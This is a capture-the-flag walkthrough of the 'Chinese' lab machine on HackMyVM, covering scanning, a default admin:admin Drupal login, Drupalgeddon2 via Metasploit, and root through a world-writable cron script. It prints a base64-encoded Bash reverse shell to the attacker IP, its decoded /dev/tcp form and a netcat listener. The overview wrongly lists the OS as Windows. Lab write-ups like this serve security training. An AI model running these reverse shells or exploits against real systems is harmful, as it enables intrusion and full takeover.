+++
title = "Chinese - Walkthrough"
date = "2026-11-14"
author = "nvru"
description = "Walkthrough for the Chinese machine (Easy Linux)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "apache",
  "drupal",
  "drupalgeddon2",
  "metasploit",
  "cron",
  "world-writable",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview


- **Platform**: `HackMyVm`
- **Difficulty:** `Easy`
- **OS**: `Windows`
- **Attacker IP:** `192.168.155.142`
- **Target Machine IP:** `192.168.155.52`

The objective was to enumerate the target, identify the exposed services, gain initial access by abusing a vulnerable Drupal 7 installation with Drupalgeddon2, and escalate privileges by modifying a root-owned script executed periodically by cron.

---

## Port Scanning

### RustScan

```bash
rustscan -a 192.168.155.52 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT      STATE SERVICE REASON  VERSION
22/tcp    open  ssh     syn-ack OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey:
|   1024 64:cb:cb:c4:71:64:07:91:29:a7:81:da:00:ca:cd:7d (DSA)
|   2048 99:20:30:59:a7:03:9e:fa:9d:12:bb:39:64:54:0a:0b (RSA)
|   256 6a:c9:ba:44:fc:d2:d5:b0:27:bf:f8:71:3b:23:2a:38 (ECDSA)
|_  256 cb:2c:93:2b:30:d2:03:25:f0:6b:84:c2:de:12:8d:09 (ED25519)
80/tcp    open  http    syn-ack Apache httpd 2.4.10 ((Debian))
|_http-title: Welcome to 192.168.226.134 | 192.168.226.134
| http-robots.txt: 36 disallowed entries
| /includes/ /misc/ /modules/ /profiles/ /scripts/
| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt
| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt
| /LICENSE.txt /MAINTAINERS.txt /update.php /UPGRADE.txt /xmlrpc.php
| /admin/ /comment/reply/ /filter/tips/ /node/add/ /search/
| /user/register/ /user/password/ /user/login/ /user/logout/ /?q=admin/
| /?q=comment/reply/ /?q=filter/tips/ /?q=node/add/ /?q=search/
|_/?q=user/password/ /?q=user/register/ /?q=user/login/ /?q=user/logout/
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-favicon: Unknown favicon MD5: CF2445DCB53A031C02F9B57E2199BC03
|_http-server-header: Apache/2.4.10 (Debian)
|_http-generator: Drupal 7 (http://drupal.org)
111/tcp   open  rpcbind syn-ack 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          34491/udp6  status
|   100024  1          35965/tcp6  status
|   100024  1          52659/tcp   status
|_  100024  1          56479/udp   status
52659/tcp open  status  syn-ack 1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The target exposed three services:

- **22** - SSH
- **80** - Apache HTTP Server (Drupal 7)
- **111** - rpcbind, with a related `status` service on port **52659**

The web application immediately stood out as the primary attack surface.

---

## Enumeration

### HTTP Enumeration

Browsing to port **80** revealed a default Drupal installation.

Nmap identified the CMS as **Drupal 7**, which is heavily outdated. The latest Drupal release at the time of testing was version 11, so this version was a strong candidate for known vulnerabilities.

![Drupal login](/images/hmv/chinese/http.png)

The `robots.txt` file also exposed the standard Drupal paths, including:

```text
/admin/
/user/login/
/user/register/
/user/password/
/xmlrpc.php
/update.php
```

Because the login page was available, I first tried a few common credential pairs manually. Starting with the classic `admin:admin` combination, the login succeeded on the first attempt.

![Drupal admin](/images/hmv/chinese/admin.png)

---

## Initial Access

### Drupalgeddon2

With valid administrator access and the Drupal version disclosed, I searched for a public exploit. The Metasploit module for **Drupalgeddon2** was available and matched the target.

```bash
msfconsole
```

```text
use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS 192.168.155.52
set LHOST 192.168.155.142
set LPORT 4444
run
```

The module confirmed that the target was vulnerable and returned a Meterpreter session.

![Metasploit Drupalgeddon2](/images/hmv/chinese/shell.png)

Dropping into a system shell provided code execution as **www-data**.

```text
shell
whoami
```

```text
www-data
```

---

## Privilege Escalation

### www-data Enumeration

The first checks were for the usual privilege escalation paths.

Checking `sudo`:

```bash
sudo -l
```

A password was requested and none was available.

![No sudo](/images/hmv/chinese/no_sudo.png)

I also checked whether `doas` was installed as an alternative.

```bash
which doas
echo $PATH | tr ":" "\n"
```

![No doas](/images/hmv/chinese/no_doas.png)

Neither `sudo` nor `doas` provided a path forward, so I continued with local enumeration.

### User Enumeration

Listing the system accounts revealed one non-default user named `a`.

```bash
cat /etc/passwd | grep sh$
```

```text
root:x:0:0:root:/root:/bin/bash
speech-dispatcher:x:110:29:Speech Dispatcher,,,:/var/run/speech-dispatcher:/bin/sh
a:x:1000:1000:a,,,:/home/a:/bin/bash
```

![Users](/images/hmv/chinese/a_user.png)

The home directory of `a` contained several directories with unusual names that rendered as question marks, likely due to non-ASCII characters.

![User a home](/images/hmv/chinese/a_home.png)

Nothing in the home directory provided a direct escalation path, so I moved on to the rest of the filesystem.

---

### /opt/task.sh

Enumerating `/opt` revealed a script named `task.sh`.

```bash
cat task.sh
ls -la
```

![Task script](/images/hmv/chinese/task.png)

The script was owned by **root** and was executable by everyone. Even more importantly, the permissions were `777`, meaning it was writable by any user.

```text
-rwxrwxrwx 1 root root 12 Sep 13 10:44 task.sh
```

Checking `/etc/crontab` showed that root executed this script on a recurring schedule.

```bash
cat /etc/crontab
```

![Root crontab](/images/hmv/chinese/crontab.png)

```text
* * * * * root /opt/task.sh
```

Because the script was world-writable, any modification would be executed as **root** the next time cron ran the job.

---

### Modifying the Cron Script

I replaced the contents of `task.sh` with a base64-encoded Bash reverse shell.

```bash
#!/bin/bash

printf KGJhc2ggPiYgL2Rldi90Y3AvMTkyLjE2OC4xNTUuMTQyLzM4MSAwPiYxKQ== | base64 -d | bash
```

The encoded payload decodes to:

```bash
(bash >& /dev/tcp/192.168.155.142/381 0>&1)
```

![Reverse shell payload](/images/hmv/chinese/rev_shell_code.png)

On the attacker machine, I started a listener on the same port.

```bash
nc -lvnp 381
```

Once cron executed the modified script as root, the reverse shell connected back.

![Root shell](/images/hmv/chinese/root_shell.png)

```text
whoami
root
```

Root access was obtained.

---

## Cleanup

Since the cron job continues to run, the modified `task.sh` was restored to its original contents to avoid leaving a persistent backdoor.

```bash
#!/bin/bash
```

---

## Credentials

```text
Drupal:
    admin:admin
```

---

## Flags

```text
user:CHINESE{web_low_privilege_success}

root:flag{You win!}
```
